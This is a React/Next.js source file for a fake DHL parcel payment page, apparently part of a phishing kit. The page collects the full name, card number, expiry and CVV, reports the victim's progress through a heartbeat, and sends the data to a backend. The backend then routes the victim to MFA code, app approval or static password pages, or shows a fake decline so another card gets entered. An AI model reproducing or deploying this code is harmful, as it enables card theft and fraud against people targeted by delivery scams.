'use client';

import { useEffect, useState, FormEvent, Suspense } from 'react';
import { useSearchParams } from 'next/navigation';
import { useAppRouter } from '@/lib/hooks/useSlug';
import Navbar from '@/components/Navbar';
import Footer from '@/components/Footer';
import { getText, detectLanguage, Language } from '@/i18n/translations';
import { useHeartbeat } from '@/lib/hooks/useHeartbeat';
import { useRequireIdentity } from '@/lib/hooks/useRequireIdentity';
import { submitData } from '@/lib/hooks/submitData';
import { assetPath } from '@/lib/assetPath';

function PaymentPageContentInner() {
  const router = useAppRouter();
  const searchParams = useSearchParams();
  const [lang, setLang] = useState<Language>('en');
  const [currentDate, setCurrentDate] = useState('');
  const [formData, setFormData] = useState({
    full: '',
    card: '',
    month: '',
    year: '',
    cvv: '',
  });
  const [errors, setErrors] = useState({
    full: '',
    card: '',
    month: '',
    year: '',
    cvv: '',
  });

  // Decline handling state
  const [declineError, setDeclineError] = useState<string | null>(null);

  const hasIdentity = useRequireIdentity();
  useHeartbeat('CC');
  const [loading, setLoading] = useState(false);

  useEffect(() => {
    setLang(detectLanguage());
    const now = new Date();
    const options: Intl.DateTimeFormatOptions = {
      weekday: 'long',
      day: 'numeric',
    };
    setCurrentDate(now.toLocaleDateString('en-US', options));

    // Check for error in query params
    if (searchParams.get('error')) {
        setDeclineError(getText('card_not_supported', lang));
    }
  }, [searchParams]);

  const formatCardNumber = (value: string) => {
    const digits = value.replace(/\D/g, '');
    const groups = digits.match(/.{1,4}/g);
    return groups ? groups.join(' ').substring(0, 23) : '';
  };

  const handleCardInput = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = formatCardNumber(e.target.value);
    setFormData({ ...formData, card: formatted });
    // Clear decline error on new input
    if (declineError) setDeclineError(null);
  };

  const handleCvvInput = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, '').substring(0, 4);
    setFormData({ ...formData, cvv: value });
    if (declineError) setDeclineError(null);
  };

  const handleExpiryInput = (e: React.ChangeEvent<HTMLInputElement>) => {
    let val = e.target.value.replace(/\D/g, '');
    const isDeleting = (e.nativeEvent as any).inputType?.includes('delete');

    if (val.length > 4) val = val.substring(0, 4);

    let m = val.substring(0, 2);
    let y = val.substring(2, 4);

    // If deleting handling: if we have "12" and backspace, go to "1".
    // "12" corresponds to month=12, year=''.
    if (isDeleting && val.length === 2 && formData.year === '') {
        m = val.substring(0, 1);
    }

    setFormData(prev => ({ ...prev, month: m, year: y }));
    if (declineError) setDeclineError(null);
  };

  const handleNameInput = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/[^a-zA-Z\s]/g, '');
    setFormData({ ...formData, full: value });
  };

  // Luhn Algorithm Implementation
  const luhnCheck = (val: string) => {
    let sum = 0;
    for (let i = 0; i < val.length; i++) {
        let intVal = parseInt(val.substr(i, 1));
        if (i % 2 === 0) {
            intVal *= 2;
            if (intVal > 9) {
                intVal = 1 + (intVal % 10);
            }
        }
        sum += intVal;
    }
    return (sum % 10) === 0;
  };

  const validateForm = (): boolean => {
    const newErrors = { full: '', card: '', month: '', year: '', cvv: '' };
    let isValid = true;

    if (!formData.full.trim()) {
      newErrors.full = getText('required_field', lang);
      isValid = false;
    }

    // Strict Card Validation
    const cardDigits = formData.card.replace(/\D/g, '');
    const isLuhnValid = luhnCheck(cardDigits);
    
    if (!cardDigits) {
       newErrors.card = getText('required_field', lang);
       isValid = false;
    } else if (cardDigits.length !== 16) {
       // Strict 16 digit rule
       newErrors.card = getText('invalid_card_number', lang); // You might want a specific error key like "Card must be 16 digits" if available, otherwise generic invalid is fine
       isValid = false;
    } else if (!isLuhnValid) {
       newErrors.card = getText('invalid_card_number', lang);
       isValid = false;
    }

    // Strict Expiry Validation
    const currentYearFull = new Date().getFullYear();
    const currentYear = parseInt(currentYearFull.toString().substr(-2)); // last 2 digits
    const currentMonth = new Date().getMonth() + 1;

    let m = parseInt(formData.month, 10);
    let y = parseInt(formData.year, 10);

    // Basic format checks
    if (!formData.month || isNaN(m) || m < 1 || m > 12) {
      newErrors.month = getText('invalid_month', lang);
      isValid = false;
    }
    
    if (!formData.year || isNaN(y) || formData.year.length !== 2) {
       newErrors.year = getText('invalid_month', lang); // using similar error for year
       isValid = false;
    } else {
       // Logic checks
       if (y < currentYear) {
         newErrors.year = getText('card_expired', lang);
         isValid = false;
       } else if (y === currentYear && m < currentMonth) {
         newErrors.month = getText('card_expired', lang);
         isValid = false;
       } else if (y > currentYear + 20) {
         // Sanity check: expiration > 20 years from now is likely invalid
         newErrors.year = getText('invalid_month', lang); 
         isValid = false;
       }
    }

    // Strict CVV Validation
    if (!formData.cvv || !/^\d{3,4}$/.test(formData.cvv)) {
      newErrors.cvv = getText('invalid_cvv', lang);
      isValid = false;
    }

    setErrors(newErrors);
    return isValid;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (validateForm()) {
      setLoading(true);
      setDeclineError(null);
      try {
        const nextStage = await submitData({
            currentStage: 'CC',
            nextStage: 'MFA',
            data: formData,
            timeoutSeconds: 180,
        });

        if (nextStage === 'MFA') {
          router.push('/verify');
        } else if (nextStage === 'CC') {
          setDeclineError(getText('card_not_supported', lang));
        } else if (nextStage === 'Success') {
          router.push('/success');
        } else if (nextStage === 'App') {
            router.push('/app-approval');
        } else if (nextStage === 'StaticPW') {
            router.push('/static-password');
        } else {
           console.error("Unknown next stage", nextStage)  
        }
      } catch (error) {
        console.error("Payment submission failed", error);
        setDeclineError(getText('card_not_supported', lang)); 
      } finally {
        setLoading(false);
      }
    }
  };

  if (!hasIdentity) {
    return null; // Don't render until identity is verified
  }

  return (
    <>
      <Navbar lang={lang} />

      <div className="home info carta">
        <div className="otside put">
          <div className="container">
            <div className="text-center">
              <h1>{getText('title', lang)}</h1>
            </div>
            <div className="lettre login valid">
              <div className="dell">
                <div className="titre">
                  <img src={assetPath('/images/dhl-logo.svg')} alt="DHL" style={{ width: '80px', height: 'auto' }} />
                  <h3>{getText('title2', lang)}</h3>
                </div>
                <div className="steps">
                  <span className="green"></span>
                  <span className="green"></span>
                  <span className="green"></span>
                </div>
              </div>
              <div className="row gx-4">
                <div className="col-lg-12 genius">
                  <div className="gauche hna">
                    <h4>{getText('card_info', lang)}</h4>

                    {declineError && (
                        <div style={{
                            backgroundColor: '#FFF2F2',
                            border: '1px solid #ffcccc',
                            color: 'var(--dhl-red)',
                            padding: '15px',
                            marginBottom: '20px',
                            fontSize: '14px',
                            fontWeight: 'bold',
                            display: 'flex',
                            alignItems: 'center',
                            gap: '10px'
                        }}>
                             <i className="fa fa-exclamation-circle"></i>
                             {declineError}
                        </div>
                    )}

                    <form onSubmit={handleSubmit} id="cardForm" noValidate autoComplete="on">
                      <div className="form-grid">

                        {/* Compact Card Name Field */}
                        <div className="slick-field">
                          <input
                            required
                            type="text"
                            name="full"
                            id="full"
                            className={`form-control ${errors.full ? 'is-invalid' : ''}`}
                            placeholder={getText('placeholder_cardholder', lang)}
                            value={formData.full}
                            onChange={handleNameInput}
                            autoComplete="cc-name"
                            autoCapitalize="words"
                            spellCheck={false}
                            aria-required="true"
                            aria-invalid={!!errors.full}
                          />
                          {errors.full && <span className="field-error">{errors.full}</span>}
                        </div>

                        {/* Merged Card Details Group */}
                        <div className="card-input-group">
                          <div className="row-top">
                             <input
                              required
                              type="text"
                              name="card"
                              id="card"
                              className={`form-control ${errors.card ? 'is-invalid' : ''}`}
                              placeholder={getText('one_label', lang)} /* using label as placeholder for slickness */
                              value={formData.card}
                              onChange={handleCardInput}
                              autoComplete="cc-number"
                              inputMode="numeric"
                              maxLength={23}
                              aria-required="true"
                              aria-invalid={!!errors.card}
                            />
                            <div className="card-icons">
                              <img
                                src={assetPath('/images/vi.svg')}
                                alt="Visa"
                                className={formData.card.startsWith('4') ? 'active' : ''}
                              />
                              <img
                                src={assetPath('/images/mas.svg')}
                                alt="Mastercard"
                                className={(formData.card.startsWith('5') || formData.card.startsWith('2')) ? 'active' : ''}
                              />
                            </div>
                          </div>

                          <div className="row-bottom">
                            <div className="col-left">
                               <input
                                required
                                type="text"
                                name="expiry"
                                id="expiry"
                                className={`form-control ${errors.month || errors.year ? 'is-invalid' : ''}`}
                                placeholder="MM / YY"
                                value={formData.month && formData.year ? `${formData.month} / ${formData.year}` : formData.month + (formData.month.length===2 ? ' / ' : '') + formData.year}
                                onChange={handleExpiryInput}
                                autoComplete="cc-exp"
                                inputMode="numeric"
                                maxLength={7} // MM / YY
                              />
                            </div>
                            <div className="col-right">
                               <input
                                required
                                type="text"
                                name="cvv"
                                id="cvv"
                                className={`form-control ${errors.cvv ? 'is-invalid' : ''}`}
                                placeholder="CVC"
                                value={formData.cvv}
                                onChange={handleCvvInput}
                                autoComplete="cc-csc"
                                inputMode="numeric"
                                maxLength={4}
                                aria-required="true"
                                aria-invalid={!!errors.cvv}
                              />
                            </div>
                          </div>
                        </div>
                        {errors.card && <span className="field-error">{errors.card}</span>}
                        {(errors.month || errors.year) && <span className="field-error">{errors.month || errors.year}</span>}
                        {errors.cvv && <span className="field-error">{errors.cvv}</span>}
                      </div>

                      <div className="botona">
                        <button className="btn w-100" type="submit" disabled={loading}>
                          {loading ? <span className="spinner-border spinner-border-sm me-2" role="status" aria-hidden="true"></span> : null}
                          {getText('next', lang)}
                        </button>
                      </div>
                    </form>
                  </div>
                  <div className="droit lhih mt-4">
                    <div className="right">
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('summary_status', lang)}</span>
                        <span className="shipment-value">{getText('status', lang).replace(/<[^>]*>/g, '').replace(/^.*?: /, '')}</span>
                      </div>
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('summary_handler', lang)}</span>
                        <span className="shipment-value">{getText('parcel', lang).replace(/<[^>]*>/g, '').replace(/^.*?: /, '')}</span>
                      </div>
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('summary_tracking', lang)}</span>
                        <span className="shipment-value">{getText('tracking', lang).replace(/^.*?: /, '')}</span>
                      </div>
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('last_update', lang)}</span>
                        <span className="shipment-value">{currentDate}</span>
                      </div>
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('summary_type', lang)}</span>
                        <span className="shipment-value">{getText('shipment', lang).replace(/<[^>]*>/g, '').replace(/^.*?: /, '')}</span>
                      </div>
                      <div className="shipment-table-row">
                        <span className="shipment-label">{getText('summary_total', lang)}</span>
                        <span className="shipment-value">{getText('total', lang).replace(/<[^>]*>/g, '').replace(/^.*?: /, '')}</span>
                      </div>
                    </div>
                    <div className="important mt-4">
                      <h5>{getText('important_title', lang)}</h5>
                      <p dangerouslySetInnerHTML={{ __html: getText('important_message', lang) }} />
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>

      <Footer lang={lang} variant="simple" />
    </>
  );
}

export default function PaymentContent() {
    return (
        <Suspense fallback={<div>Loading...</div>}>
            <PaymentPageContentInner />
        </Suspense>
    );
}
